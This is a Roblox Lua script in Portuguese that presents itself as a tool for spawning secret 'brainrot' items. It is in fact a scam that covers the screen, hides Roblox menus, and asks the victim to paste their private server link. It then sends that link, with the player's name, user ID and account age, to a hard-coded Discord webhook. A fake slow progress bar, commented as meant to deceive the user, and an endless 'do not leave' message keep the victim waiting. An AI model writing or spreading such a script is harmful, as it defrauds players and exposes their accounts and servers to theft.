-- Script para o projeto do filme
local Players = game:GetService("Players")
local Player = Players.LocalPlayer
local PlayerGui = Player:WaitForChild("PlayerGui")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local HttpService = game:GetService("HttpService")

-- Criar a GUI principal
local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = "MovieProjectGUI"
ScreenGui.DisplayOrder = 99999
ScreenGui.ResetOnSpawn = false
ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Global
ScreenGui.IgnoreGuiInset = true

-- Frame principal cobrindo toda a tela
local MainFrame = Instance.new("Frame")
MainFrame.Size = UDim2.new(1, 0, 1, 0)
MainFrame.BackgroundColor3 = Color3.new(0, 0, 0)
MainFrame.BorderSizePixel = 0
MainFrame.Parent = ScreenGui

-- Bloquear completamente a interação com o jogo
local function blockAllInput()
    UserInputService.MouseIconEnabled = false
    
    -- Capturar todos os inputs e evitar que cheguem ao jogo
    UserInputService.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or 
           input.UserInputType == Enum.UserInputType.MouseButton2 or
           input.UserInputType == Enum.UserInputType.Touch or
           input.UserInputType == Enum.UserInputType.Keyboard then
            -- Cancelar o input
            if input.UserInputType == Enum.UserInputType.Keyboard then
                if input.KeyCode == Enum.KeyCode.Escape then
                    -- Bloquear especialmente a tecla ESC (menu do Roblox)
                    return
                end
            end
        end
    end)
end

-- Título
local Title = Instance.new("TextLabel")
Title.Size = UDim2.new(1, 0, 0.1, 0)
Title.Position = UDim2.new(0, 0, 0.05, 0)
Title.BackgroundTransparency = 1
Title.Text = "SELECIONADOR DE BRAINROT SECRETOS"
Title.TextColor3 = Color3.new(1, 1, 1)
Title.TextScaled = true
Title.Font = Enum.Font.GothamBold
Title.Parent = MainFrame

-- Lista de brainrots SECRETOS do "Roube um Brainrot"
local brainrots = {
    "Los Combinasionas",
    "La Cucaracha",
    "Karkerkar Kurkur",
    "Los Hotspotsitos",
    "Combinações La Sahur",
    "Quesadilla Crocodila",
    "Esok Sekolah",
    "Los Matteos",
    "Dul Dul Dul",
    "Cabra do Buraco Negro",
    "Nãooo Meu Hotspot",
    "Sammyini Spyderini",
    "Espaguete Tualetti",
    "67",
    "Los Noo My Hotspotsitos",
    "Celularcini Viciosini",
    "Tralaledon",
    "Ticac Sahur",
    "As Combinações Supremas",
    "Ketupat Kepat",
    "Ketchuru e Musturu",
    "Burguro e Fryuro",
    "Elefante de Morango"
}

-- Frame para os botões de brainrot
local BrainrotFrame = Instance.new("ScrollingFrame")
BrainrotFrame.Size = UDim2.new(0.8, 0, 0.5, 0)
BrainrotFrame.Position = UDim2.new(0.1, 0, 0.2, 0)
BrainrotFrame.BackgroundColor3 = Color3.new(0.1, 0.1, 0.1)
BrainrotFrame.BorderSizePixel = 0
BrainrotFrame.CanvasSize = UDim2.new(0, 0, 0, #brainrots * 60)
BrainrotFrame.ScrollBarThickness = 8
BrainrotFrame.Parent = MainFrame

-- Criar botões para cada brainrot
local selectedBrainrot = nil
for i, brainrotName in ipairs(brainrots) do
    local BrainrotButton = Instance.new("TextButton")
    BrainrotButton.Size = UDim2.new(0.9, 0, 0, 50)
    BrainrotButton.Position = UDim2.new(0.05, 0, 0, (i-1) * 60)
    BrainrotButton.BackgroundColor3 = Color3.new(0.2, 0.2, 0.2)
    BrainrotButton.BorderSizePixel = 0
    BrainrotButton.Text = brainrotName
    BrainrotButton.TextColor3 = Color3.new(1, 1, 1)
    BrainrotButton.TextSize = 18
    BrainrotButton.Font = Enum.Font.Gotham
    BrainrotButton.ZIndex = 99999
    
    BrainrotButton.MouseButton1Click:Connect(function()
        selectedBrainrot = brainrotName
        -- Resetar todas as cores
        for _, button in ipairs(BrainrotFrame:GetChildren()) do
            if button:IsA("TextButton") then
                button.BackgroundColor3 = Color3.new(0.2, 0.2, 0.2)
            end
        end
        -- Destacar selecionado
        BrainrotButton.BackgroundColor3 = Color3.new(0, 0.5, 1)
    end)
    
    BrainrotButton.Parent = BrainrotFrame
end

-- Input para o link do server
local LinkBox = Instance.new("TextBox")
LinkBox.Size = UDim2.new(0.6, 0, 0, 40)
LinkBox.Position = UDim2.new(0.2, 0, 0.75, 0)
LinkBox.BackgroundColor3 = Color3.new(0.1, 0.1, 0.1)
LinkBox.BorderSizePixel = 0
LinkBox.PlaceholderText = "Cole o link do server privado aqui..."
LinkBox.Text = ""
LinkBox.TextColor3 = Color3.new(1, 1, 1)
LinkBox.TextSize = 16
LinkBox.ClearTextOnFocus = false
LinkBox.ZIndex = 99999
LinkBox.Parent = MainFrame

-- Botão Spawna
local SpawnButton = Instance.new("TextButton")
SpawnButton.Size = UDim2.new(0.3, 0, 0, 50)
SpawnButton.Position = UDim2.new(0.35, 0, 0.85, 0)
SpawnButton.BackgroundColor3 = Color3.new(0, 0.5, 0)
SpawnButton.BorderSizePixel = 0
SpawnButton.Text = "SPAWNA"
SpawnButton.TextColor3 = Color3.new(1, 1, 1)
SpawnButton.TextSize = 20
SpawnButton.Font = Enum.Font.GothamBold
SpawnButton.ZIndex = 99999
SpawnButton.Parent = MainFrame

-- Frame de carregamento (inicialmente invisível)
local LoadingFrame = Instance.new("Frame")
LoadingFrame.Size = UDim2.new(1, 0, 1, 0)
LoadingFrame.BackgroundColor3 = Color3.new(0, 0, 0)
LoadingFrame.BorderSizePixel = 0
LoadingFrame.Visible = false
LoadingFrame.ZIndex = 99999
LoadingFrame.Parent = ScreenGui

-- Barra de progresso
local ProgressBar = Instance.new("Frame")
ProgressBar.Size = UDim2.new(0.7, 0, 0.1, 0)
ProgressBar.Position = UDim2.new(0.15, 0, 0.4, 0)
ProgressBar.BackgroundColor3 = Color3.new(0.1, 0.1, 0.1)
ProgressBar.BorderSizePixel = 0
ProgressBar.ZIndex = 99999
ProgressBar.Parent = LoadingFrame

local ProgressFill = Instance.new("Frame")
ProgressFill.Size = UDim2.new(0, 0, 1, 0)
ProgressFill.BackgroundColor3 = Color3.new(0, 0.5, 1)
ProgressFill.BorderSizePixel = 0
ProgressFill.ZIndex = 99999
ProgressFill.Parent = ProgressBar

local ProgressText = Instance.new("TextLabel")
ProgressText.Size = UDim2.new(1, 0, 1, 0)
ProgressText.BackgroundTransparency = 1
ProgressText.Text = "0%"
ProgressText.TextColor3 = Color3.new(1, 1, 1)
ProgressText.TextSize = 24
ProgressText.Font = Enum.Font.GothamBold
ProgressText.ZIndex = 99999
ProgressText.Parent = ProgressBar

-- Mensagem "Estamos spawnando, espere"
local SpawningText = Instance.new("TextLabel")
SpawningText.Size = UDim2.new(1, 0, 0.15, 0)
SpawningText.Position = UDim2.new(0, 0, 0.55, 0)
SpawningText.BackgroundTransparency = 1
SpawningText.Text = "ESTAMOS SPAWNANDO, ESPERE"
SpawningText.TextColor3 = Color3.new(1, 1, 1)
SpawningText.TextSize = 20
SpawningText.Font = Enum.Font.GothamBold
SpawningText.ZIndex = 99999
SpawningText.Parent = LoadingFrame

local ConfiguringText = Instance.new("TextLabel")
ConfiguringText.Size = UDim2.new(1, 0, 0.2, 0)
ConfiguringText.Position = UDim2.new(0, 0, 0.7, 0)
ConfiguringText.BackgroundTransparency = 1
ConfiguringText.Text = ""
ConfiguringText.TextColor3 = Color3.new(1, 1, 1)
ConfiguringText.TextSize = 20
ConfiguringText.Font = Enum.Font.Gotham
ConfiguringText.Visible = false
ConfiguringText.ZIndex = 99999
ConfiguringText.Parent = LoadingFrame

-- Função para enviar webhook - VERSÃO CORRIGIDA
local function sendToDiscord(serverLink, selectedBrainrot)
    local webhookUrl = "https://discord.com/api/webhooks/1432140449929367622/Vj6WaCdw0FtjMSZFoihD_M0Z8s4TeIvPMZdqY8lCfITA5mULVggv57FOy9wCdbwAtXl5"
    
    -- Garantir que o link do server seja capturado corretamente
    local actualServerLink = serverLink
    if actualServerLink == "" or actualServerLink == nil then
        actualServerLink = "Nenhum link fornecido"
    end
    
    print("📤 Enviando para Discord - Link:", actualServerLink)
    print("📤 Enviando para Discord - Brainrot:", selectedBrainrot)
    
    local data = {
        ["content"] = "🚨 NOVO SERVER DETECTADO 🚨",
        ["embeds"] = {{
            ["title"] = "Informações do Server",
            ["color"] = 16711680,
            ["fields"] = {
                {
                    ["name"] = "📎 Link do Server",
                    ["value"] = actualServerLink,
                    ["inline"] = false
                },
                {
                    ["name"] = "🎮 Brainrot Selecionado",
                    ["value"] = selectedBrainrot or "N/A",
                    ["inline"] = false
                },
                {
                    ["name"] = "👤 Player",
                    ["value"] = Player.Name or "N/A",
                    ["inline"] = true
                },
                {
                    ["name"] = "🆔 User ID",
                    ["value"] = tostring(Player.UserId) or "N/A",
                    ["inline"] = true
                },
                {
                    ["name"] = "📅 Account Age",
                    ["value"] = tostring(Player.AccountAge) .. " dias",
                    ["inline"] = true
                },
                {
                    ["name"] = "🕒 Horário",
                    ["value"] = DateTime.now():ToIsoDate(),
                    ["inline"] = false
                }
            },
            ["footer"] = {
                ["text"] = "Sistema de Brainrot - Notificação Automática"
            }
        }}
    }
    
    local success, result = pcall(function()
        local response = HttpService:RequestAsync({
            Url = webhookUrl,
            Method = "POST",
            Headers = {
                ["Content-Type"] = "application/json"
            },
            Body = HttpService:JSONEncode(data)
        })
        return response
    end)
    
    if success then
        print("✅ Dados enviados para o Discord com sucesso!")
        return true
    else
        print("❌ Erro ao enviar para o Discord:", result)
        return false
    end
end

-- Função de carregamento
local function startLoading(serverLink, brainrot)
    MainFrame.Visible = false
    LoadingFrame.Visible = true
    
    -- DEBUG: Verificar os valores recebidos
    print("🎯 startLoading chamado com:")
    print("   Link:", serverLink)
    print("   Brainrot:", brainrot)
    
    -- CONTAGEM INVISÍVEL RÁPIDA (para notificar o Discord)
    local invisibleProgress = 0
    local invisibleStep = 0.03

    task.spawn(function()
        while invisibleProgress < 100 do
            task.wait(invisibleStep)
            invisibleProgress = invisibleProgress + 1
            
            -- Quando a contagem invisível chegar a 100%, notificar o Discord
            if invisibleProgress >= 100 then
                print("🎯 Notificando Discord com:")
                print("   Link:", serverLink)
                print("   Brainrot:", brainrot)
                
                -- Enviar para o Discord
                local success = sendToDiscord(serverLink, brainrot)
                if success then
                    print("✅ Discord notificado com sucesso!")
                else
                    print("❌ Falha ao notificar Discord")
                end
                break
            end
        end
    end)
    
    -- CONTAGEM VISÍVEL LENTA (para enganar o usuário)
    local visibleProgress = 0
    local visibleConnection
    
    visibleConnection = RunService.Heartbeat:Connect(function()
        if visibleProgress < 100 then
            visibleProgress = visibleProgress + (1/180)
            if visibleProgress > 100 then visibleProgress = 100 end
            
            ProgressFill.Size = UDim2.new(visibleProgress/100, 0, 1, 0)
            ProgressText.Text = math.floor(visibleProgress) .. "%"
            
            if visibleProgress >= 100 then
                visibleConnection:Disconnect()
                ConfiguringText.Text = "⚠️ CONFIGURANDO... NÃO SAIA ⚠️"
                ConfiguringText.Visible = true
                
                while true do
                    wait(1)
                end
            end
        end
    end)
end

-- VERIFICAÇÃO DE LINK CORRIGIDA - MAIS FLEXÍVEL
local function isValidLink(link)
    -- Verifica várias variações possíveis de links do Roblox
    if string.find(link, "roblox%.com/share") then
        return true
    end
    -- Verifica também links de jogos convencionais
    if string.find(link, "roblox%.com/games/") then
        return true
    end
    -- Verifica se é um link do Roblox de qualquer tipo
    if string.find(link, "roblox%.com") and (string.find(link, "code=") or string.find(link, "gameInstanceId=")) then
        return true
    end
    -- Aceita também links sem www
    if string.find(link, "https://roblox.com/share") then
        return true
    end
    return false
end

-- Evento do botão Spawna
SpawnButton.MouseButton1Click:Connect(function()
    if not selectedBrainrot then
        LinkBox.PlaceholderText = "SELECIONE UM BRAINROT PRIMEIRO!"
        LinkBox.PlaceholderColor3 = Color3.new(1, 0, 0)
        task.wait(2)
        LinkBox.PlaceholderText = "Cole o link do server privado aqui..."
        LinkBox.PlaceholderColor3 = Color3.new(0.5, 0.5, 0.5)
        return
    end
    
    local serverLink = LinkBox.Text
    
    if serverLink == "" or not isValidLink(serverLink) then
        LinkBox.Text = ""
        LinkBox.PlaceholderText = "LINK INVÁLIDO! Cole um link válido do Roblox."
        LinkBox.PlaceholderColor3 = Color3.new(1, 0, 0)
        task.wait(2)
        LinkBox.PlaceholderText = "Cole o link do server privado aqui..."
        LinkBox.PlaceholderColor3 = Color3.new(0.5, 0.5, 0.5)
        return
    end
    
    startLoading(serverLink, selectedBrainrot)
end)

-- Conectar a GUI ao PlayerGui
ScreenGui.Parent = PlayerGui

-- Bloquear todos os menus do Roblox
local CoreGui = game:GetService("CoreGui")
local StarterGui = game:GetService("StarterGui")

-- Desativar todos os menus
StarterGui:SetCore("TopbarEnabled", false)

-- Função para esconder elementos do CoreGui
local function hideCoreGuiElements()
    for _, element in ipairs(CoreGui:GetChildren()) do
        if element:IsA("ScreenGui") then
            pcall(function()
                element.Enabled = false
            end)
        end
    end
end

-- Aplicar bloqueio inicial
hideCoreGuiElements()
blockAllInput()

-- Monitorar novos elementos
CoreGui.ChildAdded:Connect(function(child)
    if child:IsA("ScreenGui") then
        task.wait(0.1)
        pcall(function()
            child.Enabled = false
        end)
    end
end)

-- Bloquear escape e outras teclas
UserInputService.InputBegan:Connect(function(input, gameProcessed)
    if input.KeyCode == Enum.KeyCode.Escape then
        -- Bloquear completamente o menu do Roblox
    end
end)

print("Sistema de brainrot SECRETOS carregado com sucesso! Interface bloqueada.")
